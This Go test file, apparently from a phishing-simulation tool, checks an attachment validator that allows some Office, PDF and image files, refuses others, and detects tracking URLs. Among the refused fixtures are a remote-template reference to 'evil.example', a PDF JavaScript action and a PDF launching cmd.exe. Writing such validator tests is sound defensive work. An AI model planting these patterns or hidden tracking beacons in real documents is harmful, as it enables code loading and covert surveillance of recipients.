package models

import (
	"encoding/base64"
	"strings"

	check "gopkg.in/check.v1"
)

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

func (s *ModelsSuite) TestAttachmentPolicy(ch *check.C) {
	drawingRels := `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://hookline.example.com/track/attachment" TargetMode="External"/></Relationships>`
	cases := []struct {
		name, content, refusal string
	}{
		{"Gehaltsliste.xlsx", officeFile(ch, map[string]string{"[Content_Types].xml": `<Types/>`, "xl/drawings/_rels/drawing1.xml.rels": drawingRels}), ""},
		{"Rechnung.docx", officeFile(ch, map[string]string{"word/document.xml": "<w:document/>"}), ""},
		{"Plan.pdf", b64("%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF"), ""},
		{"logo.png", b64("\x89PNG\r\n\x1a\nrest"), ""},
		{"liste.csv", b64("name;abteilung\nAnna;IT\n"), ""},
		{"termin.ics", b64("BEGIN:VCALENDAR\nEND:VCALENDAR\n"), ""},
		// Macro formats are allowed and may carry a macro project.
		{"Gehaltsliste.xlsm", officeFile(ch, map[string]string{"xl/vbaProject.bin": "\x00"}), ""},
		{"Rechnung.docm", officeFile(ch, map[string]string{"word/vbaProject.bin": "\x00"}), ""},
		{"Vorlage.dotm", officeFile(ch, map[string]string{"word/vbaProject.bin": "\x00"}), ""},
		{"macroenabled.xlsm", officeFile(ch, map[string]string{"[Content_Types].xml": `<Default ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/>`}), ""},
		// A macro format that still loads a template from elsewhere is refused.
		{"remote.docm", officeFile(ch, map[string]string{"word/_rels/settings.xml.rels": `<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>`}), "template"},
		// Refused by name.
		{"Rechnung.doc", b64("\xd0\xcf\x11\xe0"), "old .doc format"},
		{"alt.xls", b64("\xd0\xcf\x11\xe0"), "old .xls format"},
		{"makro.xlsb", b64("\xd0\xcf\x11\xe0"), "old .xlsb format"},
		{"setup.exe", b64("MZ"), `type ".exe"`},
		{"script.js", b64("alert(1)"), `type ".js"`},
		{"login.html", b64("<form>"), `type ".html"`},
		{"bundle.zip", b64("PK"), `type ".zip"`},
		{"noext", b64("x"), `type ""`},
		{"../x.txt", b64("x"), "path"},
		// Refused by content, whatever the extension says.
		{"renamed.xlsx", officeFile(ch, map[string]string{"xl/vbaProject.bin": "\x00"}), "macros"},
		{"enabled.xlsx", officeFile(ch, map[string]string{"[Content_Types].xml": `<Default ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/>`}), "macro-enabled"},
		{"remote.docx", officeFile(ch, map[string]string{"word/_rels/settings.xml.rels": `<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>`}), "template"},
		{"ole.docx", officeFile(ch, map[string]string{"word/embeddings/oleObject1.bin": "\x00"}), "embedded object"},
		{"activex.docx", officeFile(ch, map[string]string{"word/activeX/activeX1.xml": "<x/>"}), "ActiveX"},
		{"notzip.xlsx", b64("not a zip"), "not a valid"},
		{"script.pdf", b64("%PDF-1.7\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>"), "JavaScript"},
		{"launch.pdf", b64("%PDF-1.7\n<< /S /Launch /F (cmd.exe) >>"), "Launch"},
		{"fake.pdf", b64("MZ"), "not a valid PDF"},
		{"fake.png", b64("MZ"), "not a valid .png"},
		{"binary.txt", b64("a\x00b"), "UTF-8"},
		{"empty.txt", "", "empty"},
		{"big.txt", b64(strings.Repeat("a", MaxAttachmentSize+1)), "larger than"},
	}
	for _, tc := range cases {
		err := Attachment{Name: tc.name, Content: tc.content}.Validate()
		info := InspectAttachment(Attachment{Name: tc.name, Content: tc.content})
		if tc.refusal == "" {
			ch.Check(err, check.IsNil, check.Commentf("%s", tc.name))
			ch.Check(info.Allowed, check.Equals, true, check.Commentf("%s", tc.name))
			continue
		}
		ch.Check(err, check.NotNil, check.Commentf("%s", tc.name))
		if err != nil {
			ch.Check(strings.Contains(err.Error(), tc.refusal), check.Equals, true, check.Commentf("%s: %v", tc.name, err))
		}
		ch.Check(info.Allowed, check.Equals, false, check.Commentf("%s", tc.name))
		ch.Check(info.Message != "", check.Equals, true, check.Commentf("%s", tc.name))
	}
}

func (s *ModelsSuite) TestAttachmentInspectFindsTracking(ch *check.C) {
	linked := `<Relationships><Relationship Id="rId1" Type="x/image" Target="https://hookline.example.com/landing/track/attachment" TargetMode="External"/></Relationships>`
	info := InspectAttachment(Attachment{Name: "a.xlsx", Content: officeFile(ch, map[string]string{"xl/drawings/_rels/drawing1.xml.rels": linked})})
	ch.Assert(info.Allowed, check.Equals, true)
	ch.Assert(info.TrackingPossible, check.Equals, true)
	ch.Assert(info.Tracking, check.Equals, true)

	word := `<w:instrText> INCLUDEPICTURE "%7b%7b.AttachmentTrackingURL%7d%7d" \d </w:instrText>`
	info = InspectAttachment(Attachment{Name: "a.docx", Content: officeFile(ch, map[string]string{"word/document.xml": word})})
	ch.Assert(info.Tracking, check.Equals, true)

	info = InspectAttachment(Attachment{Name: "a.xlsx", Content: officeFile(ch, map[string]string{"xl/workbook.xml": "<workbook/>"})})
	ch.Assert(info.Tracking, check.Equals, false)
	ch.Assert(info.TrackingPossible, check.Equals, true)

	info = InspectAttachment(Attachment{Name: "a.pdf", Content: b64("%PDF-1.7 https://x/track/attachment")})
	ch.Assert(info.TrackingPossible, check.Equals, false)
	ch.Assert(info.Tracking, check.Equals, false)

	// A macro file: the macro reads the per-recipient address from a plain
	// XML part (here a defined name), which is where tracking is detected
	// and personalised. The macro project itself is reported.
	macro := officeFile(ch, map[string]string{
		"xl/workbook.xml":   `<workbook><definedNames><definedName name="hlTrack">"https://hookline.example.com/track/attachment"</definedName></definedNames></workbook>`,
		"xl/vbaProject.bin": "\x00macrocode",
	})
	info = InspectAttachment(Attachment{Name: "report.xlsm", Content: macro})
	ch.Assert(info.Allowed, check.Equals, true)
	ch.Assert(info.TrackingPossible, check.Equals, true)
	ch.Assert(info.Tracking, check.Equals, true)
	ch.Assert(info.Macros, check.Equals, true)

	info = InspectAttachment(Attachment{Name: "plain.xlsx", Content: officeFile(ch, map[string]string{"xl/workbook.xml": "<workbook/>"})})
	ch.Assert(info.Macros, check.Equals, false)
}
